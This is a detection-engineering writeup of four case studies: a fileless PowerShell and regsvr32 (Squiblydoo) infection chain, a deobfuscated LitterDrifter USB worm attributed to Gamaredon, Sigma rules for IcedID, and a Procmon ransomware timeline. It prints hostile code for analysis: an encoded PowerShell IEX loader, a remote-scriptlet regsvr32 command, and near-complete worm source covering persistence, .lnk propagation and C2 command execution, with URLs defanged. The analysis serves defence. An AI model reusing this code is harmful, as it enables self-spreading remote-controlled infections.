# Threat Analysis & Detection Engineering Case Studies

This writeup documents four threat analysis, malware deobfuscation, and detection engineering investigations covering fileless PowerShell execution, removable-media worm analysis, Sigma rule development for IcedID, and Process Monitor (Procmon) ransomware forensics.

## Table of Contents
1. [Case Study 1: Fileless PowerShell & Living-off-the-Land (LotL) Analysis](#case-study-1-fileless-powershell--living-off-the-land-lotl-analysis)
2. [Case Study 2: PowerShell Worm Deobfuscation & Attribution (LitterDrifter)](#case-study-2-powershell-worm-deobfuscation--attribution-litterdrifter)
3. [Case Study 3: Threat Hunting & Detection Engineering (IcedID)](#case-study-3-threat-hunting--detection-engineering-icedid)
4. [Case Study 4: Ransomware Behavioral Analysis via Procmon](#case-study-4-ransomware-behavioral-analysis-via-procmon)

---

## Case Study 1: Fileless PowerShell & Living-off-the-Land (LotL) Analysis

### Scenario
An EDR alert was triggered for malicious PowerShell execution, leading to a multi-stage Living-off-the-Land (LotL) infection chain involving `regsvr32.exe`, `bitsadmin.exe`, and `cscript.exe`.

### Stage 1: Encoded PowerShell Execution
The initial command executed was:

```powershell
"powershell.exe" -nop -w hidden -c $s=New-Object IO.MemoryStream(,[Convert]::FromBase64String('H4sIA...'));
IEX (New-Object IO.StreamReader(New-Object IO.Compression.GzipStream($s,[IO.Compression.CompressionMode]::Decompress))).ReadToEnd();
```

**Execution Flags:**
*   `-nop`: Skips loading the user's PowerShell profile.
*   `-w hidden`: Hides the console window to avoid alerting the user.
*   `-c`: Executes the specified command directly without opening an interactive session.

**Deobfuscation & Behavior:**
The command decodes a Base64 string into an in-memory stream, decompresses it using Gzip, and passes the output directly to `Invoke-Expression` (`IEX`). Nothing is written to disk to evade file-based detection.

The decoded script acts as an in-memory loader containing two evasion helper functions and a secondary Base64-encoded payload. Decoding this secondary payload yields Metasploit shellcode designed to evade detection while executing the following command:

```cmd
regsvr32 /n /u /s /i:hxxp://192[.]168[.]0[.]108/payload[.]sct scrobj.dll
```

### Stage 2: Proxy Execution via `regsvr32.exe` (Squiblydoo)
`regsvr32.exe` is a legitimate, Microsoft-signed binary used to register and unregister COM objects such as DLLs. Here, the attacker abuses it as a proxy to execute remote code and bypass application allowlisting:

*   `/n`: Prevents calling `DllRegisterServer`.
*   `/u`: Invokes the unregister routine.
*   `/s`: Runs silently without displaying dialog boxes.
*   `/i`: Passes the remote URL to `DllInstall`.

By loading `scrobj.dll`, `regsvr32.exe` fetches and executes the remote scriptlet hosted at `hxxp://192[.]168[.]0[.]108/payload[.]sct`. This technique is known as **Squiblydoo** ([MITRE ATT&CK T1218.010](https://attack.mitre.org/techniques/T1218/010/), [CAR-2019-04-003](https://car.mitre.org/analytics/CAR-2019-04-003/)).

### Stage 3: Payload Staging via `bitsadmin.exe`
The attacker subsequently leveraged `bitsadmin.exe`—a native Windows utility for managing Background Intelligent Transfer Service (BITS) jobs—to download a secondary payload (`exploit.txt`) from `144[.]202[.]2[.]71`.

Abusing native, signed binaries to blend in with legitimate administrative traffic is classified as **Living off the Land** ([T1218](https://attack.mitre.org/techniques/T1218/)), and specifically **BITS Jobs** ([T1197](https://attack.mitre.org/techniques/T1197/)).

### Stage 4: In-Memory Meterpreter Injection via `cscript.exe`
The downloaded `exploit.txt` payload was executed using `cscript.exe` with the `/e:jscript` flag, forcing the Windows Script Host to interpret the `.txt` file as JScript.

Memory inspection of the `cscript.exe` process revealed injected, unbacked (`{FLOATING}`) modules belonging to a **Metasploit Meterpreter** session ([Metasploit Architecture Docs](https://docs.metasploit.com/docs/using-metasploit/advanced/meterpreter/meterpreter.html#architecture)):
*   `metsrv.dll`: The core Meterpreter server implementing the communication protocol and extension system.
*   `ext_server_stdapi`: Standard API extension implementing core post-exploitation commands.
*   `ext_server_*`: Additional environment-specific extensions.

The `{FLOATING}` designation indicates these modules exist solely in memory with no corresponding files on disk—a strong indicator of reflective DLL injection.

### Infrastructure & Attribution Assessment
*   **Observed C2 / Staging IP:** `144[.]202[.]2[.]71` (served `payload.sct` and `exploit.txt`).
*   **Attribution:** Insufficient evidence for high-confidence attribution. The observed TTPs (Metasploit, Squiblydoo, BITS abuse) are publicly documented and widely used across both criminal and state-sponsored actors. While `144[.]202[.]2[.]71` appeared in [CISA Advisory AA23-250A](https://www.cisa.gov/news-events/cybersecurity-advisories/aa23-250a), there is no corroborating TTP overlap to link this activity to the same threat actor.

---

## Case Study 2: PowerShell Worm Deobfuscation & Attribution (LitterDrifter)

### Scenario
A Base64-encoded PowerShell script was detected executing via a scheduled task on a personal workstation.

### Code Analysis & Deobfuscation
The decoded PowerShell script is broken down below by functional block. *(Note: C2 URLs and domains within the code blocks have been defanged for safety.)*

#### Initialization
```powershell
$p = [Enum]::ToObject([System.Net.SecurityProtocolType], 3072);
[System.Net.ServicePointManager]::SecurityProtocol = $p;
[Net.ServicePointManager]::ServerCertificateValidationCallback = { $true };
[environment]::CurrentDirectory = $home;
```
Enforces TLS 1.2 (`3072`), bypasses SSL/TLS certificate validation, and sets the working directory to the current user's home directory.

#### `func1`: Registry Persistence & Self-Replication
```powershell
function func1() {
    try {
        # Retrieve the Machine GUID to use as a unique Run key value name
        $name = (Get-ItemProperty registry::HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Cryptography\ -Name MachineGuid).MachineGUID;
        $ps_path = "$Env:windir\system32\WindowsPowerShell\v1.0\powershell.exe";

        # String concatenation to evade static detection
        # Resolves to: HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
        $path = 'HKCU:\SOFTWARE\Microsoft\Windows\Cur';
        $path = $path + 'rent';
        $path = $path + 'Versi';
        $path = $path + 'on\R';
        $path = $path + 'un';

        # Resolves to:
        # powershell.exe -windowstyle hidden $code=[io.file]::ReadAllText($env:USERPROFILE+'\dsnads.esr');iex $code
        $value = $ps_path + ' -windowstyle hidden $code =[io.file]::ReadAllText($env:USERPROFILE+''\dsnads.esr'');iex $code';

        Set-ItemProperty -Path $path -Name $name -Value $value;
    }
    catch {}

    try {
        # Copy payload from the current directory to the user profile
        Copy-Item .\"dsnads.esr" -Destination "$env:USERPROFILE\dsnads.esr"
    }
    catch {}
}
```
Establishes persistence via the `HKCU\...\Run` registry key using the host's `MachineGuid` as the value name. Upon user login, PowerShell silently reads and executes `%USERPROFILE%\dsnads.esr`.

#### `func2`: Malicious `.lnk` Creation
```powershell
function func2($ps_path, $IconLocation, $name, $path_to_lnk, $nametxt) {
    $WshShell = New-Object -comObject WScript.Shell;

    # Resolves to: -windowstyle hidden iex $(get-content 'dsnads.esr' | out-string)
    $arg = '-windowstyle hidden iex ';
    $arg = $arg + '$(get-content '''.ToLower();
    $arg = $arg + $nametxt;
    $arg = $arg + ''' | out-string)';

    # Create a disguised .lnk shortcut pointing to PowerShell
    $Shortcut = $WshShell.CreateShortcut($path_to_lnk + "\$name.lnk");
    $ShortCut.IconLocation = "C:\WINDOWS\system32\shell32.dll,$IconLocation";
    $Shortcut.TargetPath = $ps_path;
    $Shortcut.Arguments = $arg;
    $Shortcut.Save();

    # Copy the payload alongside the shortcut and set the Hidden attribute
    $myfile = "$path_to_lnk\$nametxt";
    $fila = "$env:USERPROFILE\dsnads.esr";
    Copy-Item $fila -Destination $myfile
    $file = Get-Item $myfile -Force
    $file.attributes = 'Hidden'
}
```
Creates a Windows shortcut (`.lnk`) disguised with a legitimate system folder icon from `shell32.dll`. When clicked, it invokes PowerShell to execute the hidden `dsnads.esr` payload located in the same directory.

#### `func3`: Lure Generation
```powershell
function func3($path_to_lnk) {
    $nametxt = 'dsnads.esr'.ToLower();
    $ps_path = 'C:\WINDOWS\system32\WindowsPowerShell\v1.0\powershell.exe'.ToLower();
    $picture_id = 3, 4, 116, 126, 127, 205, 266, 325, 314, 313
    $IconLocation = $picture_id | get-random;
    # Russian lure names: Разное = "Miscellaneous", КОМПР = "COMP"
    $name = ('КОМПР', 'Разное', 'КОМПР' | Get-Random).ToUpper();
    func2 $ps_path $IconLocation $name $path_to_lnk $nametxt;
}
```
Randomly selects an icon index and a Russian-language lure name before passing them to `func2` to generate the shortcut.

#### `func4`: C2 Check-in & Command Execution
```powershell
function func4($ip) {
    try {
        $wc = New-Object net.webclient;
        # Send hardcoded victim/campaign ID via POST to the C2
        $Doc = $wc.UploadString("hxxp://$ip/sleep.php".ToLower(), '1535390085');
    }
    catch { $ip = func6; }

    $executes = $Doc;
    $spl = 'XXXX';
    $urs = $spl.ToLower();
    # Replace placeholder 'xxxx' in the C2 response with the active C2 IP
    $executes = $executes.replace($urs, $ip);

    iex $executes; # Execute the returned PowerShell payload
    return $ip;
}
```
Handles C2 beaconing by sending a hardcoded identifier (`1535390085`) to `/sleep.php` and executing the returned PowerShell commands in memory.

#### `func5`: Removable Media Propagation
```powershell
function func5() {
    $drive = Get-WmiObject Win32_Volume -Filter "DriveType='2'"; # DriveType 2 = Removable
    $myDisk = $drive.Name;
    $myDisk | ForEach-Object {
        $childs = Get-ChildItem $drive.Name
        foreach ($childs in $childs) {
            $Attributes = [System.IO.File]::GetAttributes($childs.FullName);
            if ( $Attributes -eq [System.IO.FileAttributes]::Directory ) {
                func3 $childs.FullName # Drop a malicious .lnk in every subdirectory
            }
        }
        $freespace = $drive.freespace;
        $capacity = $drive.Capacity;
        $value = $capacity - $freespace;
        # Drop a .lnk in the root directory if at least 50KB of the drive is used
        if ($value -gt 50000) {
            func3 $drive.Name
        }
    }
}
```
Enumerates removable drives (e.g., USB flash drives) via WMI and spreads by dropping disguised `.lnk` files and hidden payloads into every subdirectory and the drive root.

#### `func6`: Dead-Drop Resolver & DNS Fallback
```powershell
function func6() {
    try {
        $http_request = New-Object -ComObject Msxml2.XMLHTTP;
        # Query a Telegram channel acting as a dead-drop resolver
        $http_request.open('POST', 'hxxps://t[.]me/s/locvaw'.ToLower(), $false);
        $http_request.setRequestHeader('Content-type'.ToLower(), 'application/x-www-form-urlencoded'.ToLower());
        $http_request.send('1535390085');
        $response = $http_request.responseText;
        # Parse and reconstruct the obfuscated C2 IP from the Telegram response
        $ip = ($response.split('*')[1]).replace('^', '.');
    }
    catch {
        # Fallback: resolve a random subdomain under a hardcoded domain
        $ip = [System.Net.Dns]::GetHostAddresses([string]$(Get-Random) + '.golowa[.]ru')
    }

    Start-Sleep -s 30;
    return $ip;
}
```
Resolves the active C2 IP address by querying a Telegram channel (`locvaw`) and parsing an obfuscated IP string. If Telegram is unreachable, it falls back to resolving a randomly generated subdomain of `golowa[.]ru`.

#### Main Execution Loop
```powershell
func1           # Establish persistence
$ip = func6;    # Resolve initial C2 IP
while ($true) {
    $ip = func4 $ip; # Beacon to C2 and execute commands
    func5;           # Propagate to removable drives
    Start-Sleep 300; # Sleep 5 minutes
}
```

### Malware Classification & Threat Attribution
*   **Type:** Worm (self-propagating via removable media — [T1091](https://attack.mitre.org/techniques/T1091/))
*   **Family:** **LitterDrifter** (high confidence based on `%USERPROFILE%` staging, USB `.lnk` spreading with Russian lure names, Telegram dead-drop C2, random subdomain fallback, and `HKCU\...\Run` persistence).
*   **Threat Actor:** **Gamaredon** ([G0047](https://attack.mitre.org/groups/G0047/)).
*   **Victimology & Objective:** Likely infected via a compromised USB drive. Gamaredon predominantly targets Ukrainian military, law enforcement, and NGO personnel with the goal of maintaining long-term persistent access and espionage.

### C2 Techniques
*   **Dead-Drop Resolver ([T1102.001](https://attack.mitre.org/techniques/T1102/001/)):** Queries `hxxps://t[.]me/s/locvaw` to retrieve the active C2 IP.
*   **Fallback Channel ([T1008](https://attack.mitre.org/techniques/T1008/)):** Falls back to DNS resolution of `<random>.golowa[.]ru` if Telegram fails.
*   **Dynamic Resolution ([T1568](https://attack.mitre.org/techniques/T1568/)):** Uses randomized subdomains to bypass static FQDN blocklists.

### Threat Hunting Recommendations
*   **Network Telemetry:** Hunt firewall/proxy logs for connections to `t[.]me/s/locvaw`, DNS queries to `*.golowa[.]ru`, and HTTP `POST` requests to `/sleep.php`.
*   **Endpoint Telemetry (EDR):**
    *   Search for the file `%USERPROFILE%\dsnads.esr` or hidden `.esr` files on removable media.
    *   Audit `HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run` for GUID-formatted value names launching `powershell.exe -windowstyle hidden`.
    *   Hunt for `.lnk` files targeting `powershell.exe` with `iex` and `get-content` arguments.
    *   Monitor for PowerShell processes executing WMI queries against `Win32_Volume` (`DriveType='2'`).

---

## Case Study 3: Threat Hunting & Detection Engineering (IcedID)

### Strategy
Based on a public threat analysis report detailing an [IcedID to Domain Compromise](https://www.cybereason.com/blog/threat-analysis-from-icedid-to-domain-compromise) intrusion, this hunting strategy uses the **Pyramid of Pain** to prioritize behavioral TTPs over brittle network IOCs.

The following three Sigma rules target distinct phases of the intrusion lifecycle—Execution, Lateral Movement, and Credential Access—all of which would have triggered within the first hour of the attack, well before data exfiltration.

### Detection 1: `rundll32.exe` Execution from User-Writeable Path
```yaml
title: Rundll32 Execution from User Writeable Path
description: Detects rundll32.exe loading a DLL from a user writeable path
logsource:
    category: process_creation
    product: windows
detection:
    selection_img:
        Image|endswith: '\rundll32.exe'
    selection_path:
        CommandLine|contains:
            - '\AppData\Local\Temp\'
            - '\AppData\Roaming\'
            - '\Users\Public\'
            - '\ProgramData\'
    condition: all of selection_*
falsepositives:
    - Software installers or updaters unpacking to Temp
level: medium
```
**Triage & Investigation:** Inspect the full command line to identify the loaded DLL (e.g., `%TEMP%\superstrqng.dll`). Perform hash/reputation lookups on the DLL and trace the parent process tree to determine how it was dropped and invoked.

### Detection 2: Remote Process Creation via WMIC
```yaml
title: Remote Process Creation with WMIC
description: Detects wmic.exe creating a remote process
logsource:
    category: process_creation
    product: windows
detection:
    selection:
        Image|endswith: '\wmic.exe'
        CommandLine|contains|all:
            - '/node:'
            - 'process'
            - 'call'
            - 'create'
    condition: selection
falsepositives:
    - Legitimate administrative activity
level: high
```
**Triage & Investigation:** Review the `/node:` target host and the remote payload being executed. Validate whether the parent process and initiating user account are authorized for remote administration, and pivot to EDR telemetry on the target host to inspect resulting child processes and network connections.

### Detection 3: Potential Kerberoasting (RC4 Ticket Request)
```yaml
title: Potential Kerberoasting
description: Detects potential Kerberoasting via RC4 Kerberos service ticket requests
logsource:
    service: security
    product: windows
detection:
    selection:
        EventID: 4769
        TicketEncryptionType: '0x17'
        Status: '0x0'
    filter:
        ServiceName|startswith: 'krbtgt'
    filter_computer:
        ServiceName|endswith: '$'
    condition: selection and not 1 of filter*
falsepositives:
    - Legacy applications that only support RC4
level: medium
```
**Triage & Investigation:** Apply threshold/aggregation logic to reduce noise from single legitimate RC4 requests. Verify whether the requesting host is a legacy system requiring RC4, whether the user/host normally accesses the requested SPN, and whether an anomalous burst of ticket requests occurred in a short window.

---

## Case Study 4: Ransomware Behavioral Analysis via Procmon

### Executive Summary
Analysis of a Process Monitor (`.pml`) capture from host `MEME` (dated `2020-05-13`) revealed a rapid ransomware infection initiated at `3:40:25 AM` when a user double-clicked `C:\Users\Malware\Desktop\flea\world.exe` (spawned by `Explorer.exe`).

1.  **Persistence:** The malware copied itself to `C:\ProgramData\Windows\csrss.exe` (masquerading as the legitimate Windows Client Server Runtime Subsystem) and created a Run key at `HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Client Server Runtime Subsystem` pointing to the copied binary.
2.  **C2 / Tor Staging:** It created a staging directory in `%TEMP%` for Tor configuration files and established a Tor connection to `dannenberg[.]torauth[.]de`.
3.  **Shadow Copy Enumeration & Encryption:** At `3:43:41 AM`, the malware executed `C:\Windows\system32\vssadmin.exe List Shadows`, dropped ransom notes (`README1.txt` through `README10.txt`), and began encrypting files on disk—renaming them with random strings and appending the `.no_more_ransom` extension.
4.  **Artifact Logging:** It wrote a Base64-encoded string (`Tm8gaXRlbXMgZm91bmQgdGhhdCBzYXRpc2Z5IHRoZSBxdWVyeS4=`) to `HKLM\SOFTWARE\Wow6432Node\System32\Configuration\sh1`, which decodes to `"No items found that satisfy the query."`—confirming no Volume Shadow Copies were present.

The entire intrusion spanned approximately **4 minutes** (`3:40:25 AM` to `3:44:18 AM`), with the file encryption phase completing in just **37 seconds** (`3:43:41 AM` to `3:44:18 AM`).

### Timeline of Events

| Time (AM) | Operation | Event |
| :--- | :--- | :--- |
| `03:40:25` | `Process Start` | `world.exe` executed by user via `Explorer.exe` |
| `03:40:26` | `CreateFile` | `%TEMP%` directory created for Tor configuration files |
| `03:40:27` | `CreateFile` | Malware copied itself to `C:\ProgramData\Windows\csrss.exe` |
| `03:40:27` | `RegSetValue` | `HKCU\...\Run` persistence key created pointing to `csrss.exe` |
| `03:40:31` | `TCP Reconnect` | Outbound Tor connection established to `dannenberg[.]torauth[.]de` |
| `03:43:41` | `Process Start` | `vssadmin.exe List Shadows` executed to enumerate Volume Shadow Copies |
| `03:43:41` | `SetRenameInformationFile` | File encryption began (`.no_more_ransom` extension appended) |
| `03:43:41` | `CreateFile` | Ransom notes (`README1.txt` – `README10.txt`) dropped at root |
| `03:43:43` | `RegSetValue` | Base64-encoded `vssadmin.exe` output saved to `HKLM\...\Configuration\sh1` |
| `03:44:18` | `SetRenameInformationFile` | File encryption completed |